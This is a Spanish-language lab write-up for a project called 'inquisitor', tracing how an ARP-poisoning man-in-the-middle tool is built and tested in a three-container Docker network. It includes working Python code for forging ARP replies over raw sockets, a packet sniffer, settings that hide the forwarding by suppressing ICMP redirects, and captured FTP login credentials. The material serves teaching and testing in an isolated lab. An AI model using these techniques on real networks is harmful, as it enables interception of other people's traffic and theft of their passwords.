# Inquisitor: de "no veo nada" a un man in the middle

Esta guía no parte del programa terminado. Sigue el camino: tres máquinas en
una red local, una de ellas eres tú, y quieres ver lo que se dicen las otras
dos por FTP. Primero se comprueba que no puedes, luego se busca por qué, sale
una hipótesis (mentir con ARP), se confirma, y cada decisión de diseño de
[`inquisitor`](../inquisitor) aparece como respuesta a un problema que se ha
visto antes.

Todas las salidas son reales. Los comandos se lanzan **en el host, desde la
carpeta `Inquisitor/`**, con Docker: `make ...` o `docker exec <contenedor>
...` (el contenedor va en el propio comando). Cuando un comando se queda
corriendo (`make attack`, el *sniffer* de la sección 2) hace falta una segunda
terminal para el resto.

Qué es fijo y qué varía:
- **Fijo**: las IP y las MAC, que se fijan en `docker-compose.yml`.
- **Varía**: el estado de las entradas ARP (`REACHABLE`, `STALE`, `DELAY`...,
  según el tiempo que haya pasado), los tiempos de `ping`, los puertos pasivos
  de FTP (`227 Entering Passive Mode`) y los nombres de las interfaces `veth`
  y del bridge.

---

## 0. El enunciado

**Qué pide.** Un programa `inquisitor` para Linux que:

- recibe al menos 4 parámetros: `<IP-src> <MAC-src> <IP-target> <MAC-target>`;
- solo acepta **IPv4**, no se cae nunca y gestiona todos los errores de entrada;
- hace **ARP poisoning en los dos sentidos** (*full duplex*);
- al pararlo con **Ctrl+C**, **restaura** las tablas ARP;
- muestra **en tiempo real los nombres de los ficheros** que se intercambian un
  cliente y un servidor FTP;
- **bonus**: `-v` muestra todo el tráfico FTP, incluido el login.

Hay que trabajar en contenedor o VM (sockets en crudo), con un Makefile que
levante todo, y preparar una batería de pruebas con FTP.

**Qué tenemos.** Una máquina Linux con Docker, Python 3 y el enunciado. Nada
más: ni servidor, ni cliente, ni red.

**Qué no sabemos todavía.** Cómo se monta un laboratorio con tres máquinas;
por qué una máquina de la misma red no ve lo que se dicen otras dos; cómo se
consigue que lo vea; cómo se reenvía el tráfico para que nadie se entere; cómo
se leen nombres de fichero dentro de las tramas; y cómo se deja todo como
estaba al salir. Cada pregunta aparece cuando el paso anterior la provoca.

---

## 1. El escenario: tres máquinas en una LAN

```sh
make            # construye las imágenes y levanta los tres contenedores
```

| Contenedor | IP | MAC | Papel |
|---|---|---|---|
| `inquisitor_server` | 10.42.0.10 | 02:42:0a:2a:00:10 | servidor FTP (vsftpd): el **source** |
| `inquisitor_victim` | 10.42.0.20 | 02:42:0a:2a:00:20 | cliente FTP: el **target** |
| `inquisitor_attacker` | 10.42.0.30 | 02:42:0a:2a:00:30 | nosotros |

Los tres cuelgan del mismo bridge de Docker: es el mismo segmento Ethernet,
como tres ordenadores enchufados al mismo switch. Solo el atacante tiene
`NET_ADMIN` extra en el compose.

El servidor tiene un usuario `ftpuser`/`ftppass`, un fichero para descargar
(`pub/report.txt`) y una carpeta para subir (`upload/`). La víctima tiene un
cliente de ejemplo, `tools/ftp_session.py`, que hace login, descarga
`report.txt` y sube `loot.txt`:

```
$ make victim
docker exec -it inquisitor_victim python3 /opt/inquisitor/ftp_session.py 10.42.0.10
logged in: 220 (vsFTPd 3.0.3)
downloaded report.txt: 61 bytes
uploaded loot.txt
```

> **vsftpd en contenedor** dio guerra: rechazaba el login con `530` porque la
> shell del usuario (`nologin`) no estaba en `/etc/shells`, y su PAM lo exige.
> `server/entrypoint.sh` la añade. Además lleva `seccomp_sandbox=NO`, que
> vsftpd suele necesitar dentro de Docker.

---

## 2. Primer intento: escuchar desde el atacante

Lo más directo: abrir en el atacante un socket que reciba **todas** las tramas
de la interfaz (`AF_PACKET` + `ETH_P_ALL`, lo mismo que hace `tcpdump` por
debajo) y contar las que son TCP al puerto 21 o desde él. El laboratorio se
acaba de levantar (`make`, o `make re` para empezar de cero).

Terminal 1, escucha 15 segundos:

```sh
docker exec inquisitor_attacker python3 -c '
import socket, time
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))  # 3 = ETH_P_ALL
s.settimeout(1)
n, fin = 0, time.time() + 15
while time.time() < fin:
    try: f = s.recv(65535)
    except socket.timeout: continue
    if f[12:14] == b"\x08\x00" and f[23] == 6 and 21 in (int.from_bytes(f[34:36], "big"), int.from_bytes(f[36:38], "big")):
        n += 1
print(n, "tramas FTP vistas")'
```

Terminal 2, mientras tanto: `make victim`. Resultado en la terminal 1:

```
0 tramas FTP vistas
```

Cero. La víctima ha hecho login, ha descargado y ha subido, y al atacante no
le ha llegado nada.

### Por qué no veo nada

El bridge se comporta como un **switch**: aprende en qué puerto está cada MAC
y manda cada trama solo al puerto de su MAC de destino. Las tramas de la
víctima van a la MAC del servidor, así que nunca salen por el puerto del
atacante.

¿Y cómo sabe la víctima la MAC del servidor? Mirando su caché ARP:

```
$ docker exec inquisitor_victim ip neigh
10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:10 REACHABLE
$ docker exec inquisitor_server ip neigh
10.42.0.20 dev eth0 lladdr 02:42:0a:2a:00:20 REACHABLE
```

(Antes de `make victim` las dos cachés estaban **vacías**: `ip neigh` no
imprimía nada. Las ha llenado la propia sesión FTP.)

- IP es nivel 3 (lógico); Ethernet es nivel 2 (MAC). Para mandar un paquete IP
  a una máquina de **tu misma red** hace falta su MAC.
- **ARP** la averigua: "¿quién tiene 10.42.0.10?" (broadcast), y el dueño
  responde "yo, en 02:42:0a:2a:00:10". La respuesta se guarda en la caché.

Las tramas solo me llegarían si en esa caché, junto a la IP del servidor,
estuviera **mi** MAC.

---

## 3. Hipótesis: mentir con ARP

ARP **no tiene autenticación**. Nadie comprueba que quien responde "10.42.0.10
está en tal MAC" sea de verdad 10.42.0.10. Si le mando a la víctima una
respuesta ARP falsa, "10.42.0.10 está en 02:42:0a:2a:00:30", debería
actualizar su caché y empezar a mandarme a mí lo que va para el servidor.

Eso solo da una dirección (víctima → servidor). Para ver también las
respuestas habrá que engañar al servidor igual. Pero primero probamos una
sola mentira, a mano.

### Primer intento: una respuesta falsa enviada a mano

Una respuesta ARP es una trama Ethernet (MAC destino, MAC origen, tipo
`0x0806`) seguida del mensaje ARP: tipo de hardware, tipo de protocolo,
tamaños, operación (2 = respuesta) y cuatro campos: MAC y IP de quien dice,
MAC e IP de a quién se lo dice. La mentira es el campo "MAC de quien dice".
La armamos con `struct` y la mandamos por un socket `AF_PACKET`, como el
*sniffer* de la sección 2. Con el laboratorio recién levantado (`make re`,
cachés vacías):

```sh
docker exec inquisitor_attacker python3 -c '
import socket, struct
mac = lambda s: bytes.fromhex(s.replace(":", ""))
ip = socket.inet_aton
yo, victima = mac("02:42:0a:2a:00:30"), mac("02:42:0a:2a:00:20")
eth = victima + yo + struct.pack("!H", 0x0806)
arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2) + yo + ip("10.42.0.10") + victima + ip("10.42.0.20")
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
s.bind(("eth0", 0))
print(s.send(eth + arp), "bytes enviados")'
```

```
42 bytes enviados
$ docker exec inquisitor_victim ip neigh
$
```

Se envía, pero la caché de la víctima sigue **vacía**: no ha pasado nada.

### Por qué no basta

Miramos cómo trata Linux las respuestas que nadie ha pedido:

```
$ docker exec inquisitor_victim cat /proc/sys/net/ipv4/conf/eth0/arp_accept
0
```

Con `arp_accept=0` (el valor por defecto), una respuesta no pedida
**actualiza** una entrada que ya existe, pero no **crea** una nueva. Así que
primero hay que provocar que la entrada exista: un `ping` de la víctima al
servidor. Y repetimos el envío justo después:

```
$ docker exec inquisitor_victim ping -c1 10.42.0.10 | head -3
PING 10.42.0.10 (10.42.0.10) 56(84) bytes of data.
64 bytes from 10.42.0.10: icmp_seq=1 ttl=64 time=0.101 ms

$ docker exec inquisitor_victim ip neigh
10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:10 REACHABLE
# (repetimos el envío a mano, justo después del ping)
42 bytes enviados
$ docker exec inquisitor_victim ip neigh
10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:10 REACHABLE
```

Ahora la entrada existe, pero **sigue con la MAC real**. Algo más la protege.
Miramos el parámetro `locktime` de la interfaz:

```
$ docker exec inquisitor_victim cat /proc/sys/net/ipv4/neigh/eth0/locktime
100
```

100 centésimas, es decir 1 s. Es coherente con lo que vemos: Linux no deja
cambiar la MAC de una entrada recién actualizada. (No lo hemos aislado más
allá de esto: sabemos que el envío inmediato falla y que, esperando, funciona.)
Esperamos un par de segundos y repetimos el envío:

```
$ docker exec inquisitor_victim ip neigh
10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:30 REACHABLE
```

Hipótesis confirmada: la víctima ya manda a la MAC del atacante lo que va al
servidor. Dos lecciones: la entrada debe existir antes, y la mentira debe
llegar un poco después de la última actualización.

### Cuánto dura una mentira

Nos preguntamos si una sola respuesta falsa basta. Con la entrada ya
envenenada, y sin que la víctima haga nada, miramos la caché cada 10 s
(salida recortada):

```
t=10s 10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:30 REACHABLE
t=30s 10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:30 REACHABLE
t=40s 10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:30 STALE
...
t=120s 10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:30 STALE
```

La mentira aguanta mientras nadie la usa. Pero en cuanto la víctima manda
tráfico a esa IP (un `ping`), la entrada se revalida y se corrige sola en
pocos segundos:

```
$ docker exec inquisitor_victim ping -c1 10.42.0.10
t=0s+ 10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:30 DELAY
t=3s+ 10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:30 DELAY
t=4s+ 10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:10 STALE
```

(Precaución, no observado: no capturamos la trama que corrige la entrada; por
el estado `DELAY` suponemos que es la comprobación ARP del propio kernel, a la
que el servidor responde con su MAC real.) La conclusión es práctica: una
mentira no basta, hay que **repetirla**. `inquisitor` la reenvía cada 2 s
(`REPOISON_EVERY`), mucho antes de que el tráfico real la deshaga.

### Los dos sentidos y el bucle

Para ver también las respuestas hay que engañar al servidor igual:
"10.42.0.20 está en 02:42:0a:2a:00:30". Es el mismo envío con los papeles
cambiados. Las dos mentiras a la vez son el **full duplex** del enunciado:

| A quién | Ethernet destino | "La IP ... | ... está en la MAC" |
|---|---|---|---|
| víctima | MAC víctima | 10.42.0.10 (servidor) | la mía |
| servidor | MAC servidor | 10.42.0.20 (víctima) | la mía |

Los cuatro parámetros del enunciado son justo lo que hace falta: las IP para
saber qué mentir, las MAC para saber a quién mandar cada mentira. Esto, en
bucle cada 2 s y precedido de un `ping` que crea las entradas, es el núcleo de
`inquisitor`.

### Comprobarlo con el programa

Primero, con el laboratorio recién levantado y sin `ping`, 5 segundos de
ataque:

```
$ docker exec inquisitor_attacker timeout -s INT 5 inquisitor 10.42.0.10 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20 >/dev/null
$ docker exec inquisitor_victim ip neigh
$ docker exec inquisitor_server ip neigh
$
```

Las dos cachés siguen vacías, como en el intento manual. Por eso `make attack`
hace un `ping` de la víctima al servidor antes de lanzar el programa (lee las
MAC de `/sys/class/net/eth0/address` y las pasa como parámetros; la primera
línea que imprime es el comando que lanza). Terminal 1:

```
$ make attack
inquisitor 10.42.0.10 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
inquisitor 1.0 on eth0 (02:42:0a:2a:00:30, 10.42.0.30)
  poisoning 10.42.0.10 (02:42:0a:2a:00:10) <-> 10.42.0.20 (02:42:0a:2a:00:20)
  watching FTP file names; Ctrl+C to stop and restore
```

Terminal 2, unos segundos después:

```
$ docker exec inquisitor_victim ip neigh
10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:30 REACHABLE
$ docker exec inquisitor_server ip neigh
10.42.0.20 dev eth0 lladdr 02:42:0a:2a:00:30 REACHABLE
```

Las dos cachés apuntan a la MAC del atacante. Full duplex confirmado.

---

## 4. Problema: ahora el tráfico es mío… ¿y llega?

Si las tramas me llegan y mi kernel las tira (no son para mi IP), la víctima
se queda sin servidor: eso no es espiar, es una **denegación de servicio**, y
además se nota. Para que el ataque sea invisible el atacante tiene que
**reenviar** cada paquete a su destino real: `net.ipv4.ip_forward=1`.

Con el ataque en marcha y el contenedor del atacante con la configuración por
defecto de Docker, el primer intento daba esto:

```
$ docker exec inquisitor_victim ping -c2 10.42.0.10
PING 10.42.0.10 (10.42.0.10) 56(84) bytes of data.
64 bytes from 10.42.0.10: icmp_seq=1 ttl=63 time=0.278 ms
From 10.42.0.30 icmp_seq=2 Redirect Host(New nexthop: 10.42.0.10)
...
```

Dos pistas:

- **`ttl=63`**, no 64: el paquete ha pasado por un salto más, el atacante,
  que lo ha reenviado. El servidor sigue respondiendo: MITM transparente.
- **`Redirect Host`**: el kernel del atacante ve que reenvía un paquete por la
  misma interfaz por la que entró y le manda a la víctima un *ICMP redirect*
  ("habla directamente con 10.42.0.10"). Es ruido que delata al atacante.

Hacen falta dos valores: `ip_forward=1` y `send_redirects=0`. Y el segundo
tiene trampa: los redirects salen si **`all` o la interfaz** dicen 1, así que
hay que poner a 0 los dos (`conf.all` y `conf.eth0`).

**Primer intento: que el programa los ponga.** La clase `Forwarding` los
escribe en `/proc/sys` al empezar y los devuelve a su valor al salir. Fuera de
Docker funciona (con root). Pero dentro del contenedor **no puede**: Docker
monta `/proc/sys` de solo lectura, incluso con `NET_ADMIN`.

```
$ docker exec inquisitor_attacker sysctl -w net.ipv4.conf.all.send_redirects=0
sysctl: permission denied on key "net.ipv4.conf.all.send_redirects"
```

La primera versión ignoraba ese error en silencio: el reenvío funcionaba solo
porque Docker ya trae `ip_forward=1`, y los redirects seguían saliendo.

**Solución: lo fija el contenedor y el programa lo comprueba.** En
`docker-compose.yml`, el atacante declara `sysctls` (los globales) y una
opción de su red, `com.docker.network.endpoint.sysctls`, para el de la
interfaz (Docker no admite los de interfaz como `sysctls` normales). Ahora:

```
$ docker exec inquisitor_attacker cat /proc/sys/net/ipv4/ip_forward /proc/sys/net/ipv4/conf/all/send_redirects /proc/sys/net/ipv4/conf/eth0/send_redirects
1
0
0
$ docker exec inquisitor_victim ping -c2 10.42.0.10        # con el ataque en marcha
PING 10.42.0.10 (10.42.0.10) 56(84) bytes of data.
64 bytes from 10.42.0.10: icmp_seq=1 ttl=63 time=0.095 ms
64 bytes from 10.42.0.10: icmp_seq=2 ttl=63 time=0.067 ms
...
```

Sigue el `ttl=63` (pasa por el atacante) y ya no hay `Redirect Host`.

Y el programa ya no calla: intenta escribir lo que puede y luego **lee el
valor en vigor**; si alguno sigue mal, lo avisa. Lanzándolo en un contenedor
sin esa configuración:

```
$ docker run --rm --cap-add NET_RAW --cap-add NET_ADMIN --network inquisitor_lan inquisitor timeout -s INT 2 inquisitor 10.42.0.10 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
inquisitor 1.0 on eth0 (72:a9:3d:38:3a:ab, 10.42.0.2)
  poisoning 10.42.0.10 (02:42:0a:2a:00:10) <-> 10.42.0.20 (02:42:0a:2a:00:20)
  watching FTP file names; Ctrl+C to stop and restore
inquisitor: warning: net.ipv4.conf.all.send_redirects is 1, should be 0 (read-only here: set it in the container configuration)
inquisitor: warning: net.ipv4.conf.eth0.send_redirects is 1, should be 0 (read-only here: set it in the container configuration)

inquisitor: restoring ARP tables...
inquisitor: done.
```

(La MAC y la IP de ese contenedor de usar y tirar varían. Después, `make re`
para dejar el laboratorio limpio.)

---

## 5. Ver los nombres de los ficheros

Con el tráfico pasando por mí, falta encontrar en él los nombres. ¿Dónde
viajan? FTP usa dos conexiones: la de **control** (puerto 21), donde van los
comandos en **texto plano** (`USER`, `PASS`, `RETR fichero`, `STOR fichero`...),
y la de **datos** (puertos pasivos, aquí 21100-21110), donde va el contenido.
Los nombres viajan en la de control, en claro: no hay nada que descifrar.

### Primer intento: el sniffer de la sección 2, imprimiendo el payload

Ya contábamos tramas al puerto 21; ahora imprimimos lo que llevan. Suponemos
cabeceras de tamaño fijo (Ethernet 14 + IP 20 + TCP 20 = 54 bytes) y
mostramos `f[54:]` de lo que va hacia el puerto 21. Con el ataque en marcha
(`make attack` en otra terminal) lanzamos ese *sniffer* y, en una tercera,
`make victim`. Salida recortada:

```
b'\x02\x04\x05\xb4\x04\x02\x08\nr\x1f\xe8\xcf\x00\x00\x00\x00\x01\x03\x03\n'
b'\x02\x04\x05\xb4\x04\x02\x08\nr\x1f\xe8\xcf\x00\x00\x00\x00\x01\x03\x03\n'
b'\x01\x01\x08\nr\x1f\xe8\xd0\xfd\x9c\xfa\x83USER ftpuser\r\n'
b'\x01\x01\x08\nr\x1f\xe8\xd0\xfd\x9c\xfa\x83USER ftpuser\r\n'
b'\x01\x01\x08\nr\x1f\xe8\xe8\xfd\x9c\xfa\x9aRETR report.txt\r\n'
b'\x01\x01\x08\nr\x1f\xe8\xe8\xfd\x9c\xfa\x9aRETR report.txt\r\n'
```

Dos problemas, a la vista:

1. **Basura delante de cada comando**: 12 bytes (`\x01\x01\x08\n...`) antes de
   `USER`. Son opciones TCP (dos NOP y la marca de tiempo): la cabecera TCP
   mide 32 bytes, no 20. El tamaño real está en el *data offset* (el nibble
   alto del byte 12 de la cabecera TCP), así que lo leemos en vez de
   suponerlo. Con la cabecera IP pasa lo mismo, su tamaño está en el IHL (el
   nibble bajo del primer byte). (Precaución, no observado: en este
   laboratorio nunca vimos opciones IP; se lee el IHL por la misma razón,
   para no depender de que la cabecera mida siempre 20.)
2. **Cada línea sale dos veces.**

### Cada línea salía dos veces

Repetimos con el *sniffer* ya leyendo IHL y *data offset*, y usando
`recvfrom` para ver el tercer campo de la dirección (el tipo de paquete):

```
pkttype 0 b'RETR report.txt\r\n'
pkttype 4 b'RETR report.txt\r\n'
pkttype 0 b'STOR loot.txt\r\n'
pkttype 4 b'STOR loot.txt\r\n'
```

Los comandos salen ya limpios, pero duplicados, y la diferencia es el tipo:
0 es `PACKET_HOST` (la trama que entra, dirigida a mi MAC) y 4 es
`PACKET_OUTGOING` (la copia que sale cuando el kernel la reenvía).
`AF_PACKET` entrega las dos, y cada nombre se imprimiría repetido. Decisión:
descartar las tramas con `PACKET_OUTGOING`.

Verificación: con el programa, cada nombre sale una sola vez (ver abajo, y el
test "no FTP line is reported twice" de `make test`).

### Un comando partido en dos paquetes

Otra pregunta: ¿qué pasa si un comando llega partido? Lo forzamos con un
cliente que manda `RETR rep` y, medio segundo después, `ort.txt\r\n`, con
`TCP_NODELAY` para que viajen en dos segmentos. `inquisitor` en marcha:

```
[ftp] download: report.txt
```

Sale entero y una sola vez, porque el payload se junta **por líneas** con un
buffer por conexión. (Precaución: no hemos visto fallar una versión sin
buffer; solo comprobamos que con él esta prueba pasa.)

### Qué sale

Con `make attack` corriendo en la terminal 1, en la terminal 2 `make victim`.
En la terminal 1 aparece:

```
[ftp] cd: pub
[ftp] download: report.txt
[ftp] cd: /upload
[ftp] upload: loot.txt
```

El nombre se saca según el verbo del cliente: `RETR` es download, `STOR`
upload, `CWD` cd, y así con `DELE`, `RNFR`/`RNTO`, `MKD`, `LIST`... Solo
cuenta el tráfico **entre las dos víctimas** y con el puerto 21 en algún
extremo.

### Bonus `-v`: todo el tráfico, login incluido

Con el laboratorio recién levantado (`make re`) y la caché llena con el `ping`
de la sección 3, en la terminal 1:

```sh
docker exec -it inquisitor_attacker inquisitor -v 10.42.0.10 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
```

Terminal 2: `make victim`. Terminal 1:

```
inquisitor 1.0 on eth0 (02:42:0a:2a:00:30, 10.42.0.30)
  poisoning 10.42.0.10 (02:42:0a:2a:00:10) <-> 10.42.0.20 (02:42:0a:2a:00:20)
  watching FTP file names and all traffic (-v); Ctrl+C to stop and restore
  <-- 220 (vsFTPd 3.0.3)
  --> USER ftpuser
  <-- 331 Please specify the password.
  --> PASS ftppass
  <-- 230 Login successful.
  --> CWD pub
[ftp] cd: pub
  <-- 250 Directory successfully changed.
  --> TYPE I
  <-- 200 Switching to Binary mode.
  --> PASV
  <-- 227 Entering Passive Mode (10,42,0,10,82,118).
  --> RETR report.txt
[ftp] download: report.txt
  <-- 150 Opening BINARY mode data connection for report.txt (61 bytes).
  <-- 226 Transfer complete.
  --> CWD /upload
[ftp] cd: /upload
  <-- 250 Directory successfully changed.
  --> TYPE I
  <-- 200 Switching to Binary mode.
  --> PASV
  <-- 227 Entering Passive Mode (10,42,0,10,82,117).
  --> STOR loot.txt
[ftp] upload: loot.txt
  <-- 150 Ok to send data.
  <-- 226 Transfer complete.
  --> QUIT
  <-- 221 Goodbye.

inquisitor: restoring ARP tables...
inquisitor: done.
```

`-->` es una línea del cliente, `<--` una respuesta del servidor. La
contraseña sale tal cual: así de expuesto está FTP. Que se vean las
respuestas del servidor demuestra que el envenenamiento es de verdad full
duplex.

---

## 6. Al parar: restaurar

Ctrl+C en la terminal de `make attack`:

```
^C
inquisitor: restoring ARP tables...
inquisitor: done.
```

`SIGINT`/`SIGTERM` paran el bucle y, en el `finally`, el programa manda 5
rondas (`RESTORE_ROUNDS`, cada 0,2 s) de respuestas ARP con las MAC
**reales**: a la víctima "10.42.0.10 está en 02:42:0a:2a:00:10" y al servidor
"10.42.0.20 está en 02:42:0a:2a:00:20".

### El primer intento dejó a las víctimas sin red

La primera versión mandaba esas respuestas fingiendo ser cada víctima
también en la **cabecera Ethernet** (MAC de origen = la real). Parecía lo más
"creíble", pero el resultado tras parar era este:

```
$ docker exec inquisitor_server ip neigh show 10.42.0.20
10.42.0.20 dev eth0 lladdr 02:42:0a:2a:00:30 REACHABLE
$ docker exec inquisitor_victim ping -c3 -W1 10.42.0.10
...
3 packets transmitted, 0 received, 100% packet loss, time 2070ms
```

El servidor seguía con la MAC del atacante, y la víctima ya **no llegaba** al
servidor (más de dos minutos y medio en una prueba). La causa: el switch
también aprende. El bridge mira la **MAC de origen** de cada trama y anota
"esta MAC está en este puerto". Al recibir del puerto del atacante tramas con
origen `…:10`, aprendió que el servidor vivía ahí (desde el host, donde corre
el daemon de Docker; los nombres `veth`/`br-` varían):

```
$ bridge fdb show br br-$(docker network inspect -f '{{.Id}}' inquisitor_lan | cut -c1-12) | grep -v permanent
02:42:0a:2a:00:20 dev vethe2afcf3 master br-225dde43d593
02:42:0a:2a:00:30 dev veth3673789 master br-225dde43d593
02:42:0a:2a:00:10 dev veth3673789 master br-225dde43d593
```

`…:10` (servidor) y `…:30` (atacante) en el **mismo puerto**. Desde ese
momento todo lo dirigido al servidor iba al atacante (que ya no reenviaba
nada), incluidas las propias respuestas de restauración: la "restauración"
dejaba un DoS hasta que la entrada del bridge caducaba (300 s).

### La solución: la verdad va dentro del ARP, no en la cabecera

Las cachés ARP se actualizan con lo que dice el **mensaje ARP** (campo
*sender hardware address*), no con la cabecera Ethernet. Así que basta con
poner la MAC real solo ahí, y dejar como origen Ethernet la del atacante, que
es la que de verdad está en ese puerto. Con el código actual, al parar:

```
^C
inquisitor: restoring ARP tables...
inquisitor: done.
```

```
$ docker exec inquisitor_victim ip neigh show 10.42.0.10
10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:10 REACHABLE
$ docker exec inquisitor_server ip neigh show 10.42.0.20
10.42.0.20 dev eth0 lladdr 02:42:0a:2a:00:20 REACHABLE
$ docker exec inquisitor_victim ping -c3 -W1 10.42.0.10 | tail -2
3 packets transmitted, 3 received, 0% packet loss, time 2110ms
rtt min/avg/max/mdev = 0.050/0.056/0.066/0.007 ms
$ bridge fdb show br br-$(docker network inspect -f '{{.Id}}' inquisitor_lan | cut -c1-12) | grep -v permanent
02:42:0a:2a:00:10 dev veth9da9c98 master br-39b344377d28
02:42:0a:2a:00:20 dev veth73894f9 master br-39b344377d28
02:42:0a:2a:00:30 dev vethfd5da5f master br-39b344377d28
```

Las dos cachés vuelven a la verdad, se hablan directamente y cada MAC está en
su propio puerto del bridge.

### Que pare enseguida

Una pregunta: ¿cuánto tarda en salir tras Ctrl+C? Medimos en el contenedor
desde que mandamos `SIGINT` hasta que el proceso termina (un script de unas
líneas con `time.time()`), tres veces, en momentos distintos del ciclo de 2 s.
Para reproducir el comportamiento de antes usamos una copia temporal del
programa con `STOP_CHECK_EVERY = 2.0` (esperar hasta la siguiente ronda de
veneno), sin tocar el original:

```
/tmp/inq_slow SIGINT a los 3.1 s -> sale tras 1.95 s
/tmp/inq_slow SIGINT a los 3.5 s -> sale tras 1.56 s
/tmp/inq_slow SIGINT a los 3.9 s -> sale tras 1.15 s
```

Casi un segundo de ese tiempo son las 5 rondas de restauración (5 x 0,2 s);
el resto es espera inútil, hasta 2 s. La causa: el bucle espera paquetes en un
`select`, y tras una señal Python **reanuda** el `select` solo (PEP 475) en
vez de volver al bucle, así que no se entera hasta que termina la espera.
Decisión: esperas cortas, de 0,2 s como mucho (`STOP_CHECK_EVERY`). Con el
programa real:

```
inquisitor SIGINT a los 3.1 s -> sale tras 1.16 s
inquisitor SIGINT a los 3.5 s -> sale tras 1.16 s
inquisitor SIGINT a los 3.9 s -> sale tras 1.14 s
```

Ahora el tiempo es casi constante: el segundo de la restauración más una
fracción. (Con la versión lenta el peor caso es 2 s de espera más 1 s de
restauración, es decir los "hasta 3 s" que comprueba el test.)

---

## 7. Errores de entrada

El enunciado pide que no se caiga nunca. ¿Qué pasa si le pasamos una IPv6,
una MAC absurda o nuestra propia dirección? Probamos, y cada caso que falla
motiva una comprobación antes de tocar la red:

```
$ docker exec inquisitor_attacker inquisitor 999.1.2.3 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
inquisitor: invalid IPv4 address: '999.1.2.3'
$ docker exec inquisitor_attacker inquisitor ::1 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
inquisitor: invalid IPv4 address: '::1'
$ docker exec inquisitor_attacker inquisitor 10.42.0.10 zz:zz:zz:zz:zz:zz 10.42.0.20 02:42:0a:2a:00:20
inquisitor: invalid MAC address: 'zz:zz:zz:zz:zz:zz'
$ docker exec inquisitor_attacker inquisitor 10.42.0.10 02:42:0a:2a:00:10 10.42.0.10 02:42:0a:2a:00:20
inquisitor: source and target are the same IP
$ docker exec inquisitor_attacker inquisitor 10.42.0.10 02:42:0a:2a:00:30 10.42.0.20 02:42:0a:2a:00:20
inquisitor: one of the given MACs is my own: give the two victims' addresses, not mine
$ docker exec inquisitor_attacker inquisitor -i eth9 10.42.0.10 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
inquisitor: no such interface: eth9
$ docker exec -u nobody inquisitor_attacker inquisitor 10.42.0.10 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
inquisitor: must be run as root (raw sockets)
$ docker exec inquisitor_attacker inquisitor 10.42.0.10 02:42:0a:2a:00:10
usage: inquisitor [-h] [-v] [-i IFACE] [-V]
                  IP-src MAC-src IP-target MAC-target
inquisitor: error: the following arguments are required: IP-target, MAC-target
$ docker exec inquisitor_attacker inquisitor -V
inquisitor 1.0
```

Todos salen con código 1, salvo los de `argparse` (falta un argumento: 2) y
`-V` (0).

- **Solo IPv4**: `inet_pton(AF_INET, ...)` rechaza IPv6 y cualquier cosa mal
  formada.
- **La MAC propia**: si una de las MAC es la mía, me estaría envenenando a mí
  mismo; se lee con el ioctl `SIOCGIFHWADDR`.
- **La interfaz** se autodetecta (la primera `UP`, que no sea `lo` y tenga
  IPv4, vía `SIOCGIFFLAGS`/`SIOCGIFADDR`) o se fuerza con `-i`.
- **En el bucle**, un `OSError` o un paquete mal formado se avisan por stderr
  y se sigue.

---

## Epílogo

### El programa por partes

| Parte | Qué hace | Nació en la sección |
|---|---|---|
| Argumentos y validación | IPv4, MAC, interfaz, root | 7 |
| Constructor de tramas ARP | las mentiras y la restauración | 3, 6 |
| Bucle de envenenamiento | repite la mentira cada 2 s | 3 |
| Sniffer FTP | lee tramas, reensambla líneas, saca nombres | 5 |
| Comprobación de `sysctl` | avisa si el reenvío o los redirects están mal | 4 |
| Parada limpia | `SIGINT`, esperas cortas, restauración | 6 |

### Cómo se ha comprobado (`make test`)

`tools/test.sh` se ejecuta en el **host** y dirige los tres contenedores con
`docker exec` (el ataque abarca los tres, no cabe en uno). Hace el `ping`
previo, arranca `inquisitor -v` en segundo plano, lanza la sesión FTP y lo
para con `SIGINT`. Con el laboratorio recién levantado (`make re`):

```
$ make test
== setup
  server 10.42.0.10 02:42:0a:2a:00:10 / victim 10.42.0.20 02:42:0a:2a:00:20 / attacker 02:42:0a:2a:00:30
  PASS  server, victim and attacker are up
  PASS  FTP server answers on port 21
== options and errors
  PASS  a bad source IPv4 is refused
  ...
  PASS  -V shows the version
== ARP poisoning (full duplex)
  PASS  victim's cache: server IP now at the attacker MAC
  PASS  server's cache: victim IP now at the attacker MAC (duplex)
  PASS  no warning about forwarding or redirects
  PASS  victim reaches the server through us, with no ICMP redirect
== FTP file-name sniffing
  PASS  a downloaded file name is shown (RETR)
  PASS  an uploaded file name is shown (STOR)
  PASS  no FTP line is reported twice (outgoing copy dropped)
  PASS  the victim still reached the server (MITM is transparent)
== bonus: verbose (-v) shows all the traffic, login included
  PASS  verbose shows the USER command
  PASS  verbose shows the PASS command
  PASS  verbose shows a server reply
== restore on stop
  PASS  it logged that it restored the tables
  PASS  Ctrl+C stops it within 3 s (restore included)
  PASS  victim's cache restored to the real server MAC
  PASS  server's cache restored to the real victim MAC
  PASS  victim -> server works after the stop
  PASS  server -> victim works after the stop

26 passed, 0 failed.
```

Los tests de restauración leen las dos cachés **antes** de generar tráfico
nuevo (si no, las víctimas reaprenderían solas y el test pasaría aunque la
restauración fallara) y comprueban la conectividad en los dos sentidos. Con
la primera versión del programa, estos tests fallan:

```
  FAIL  server's cache restored to the real victim MAC
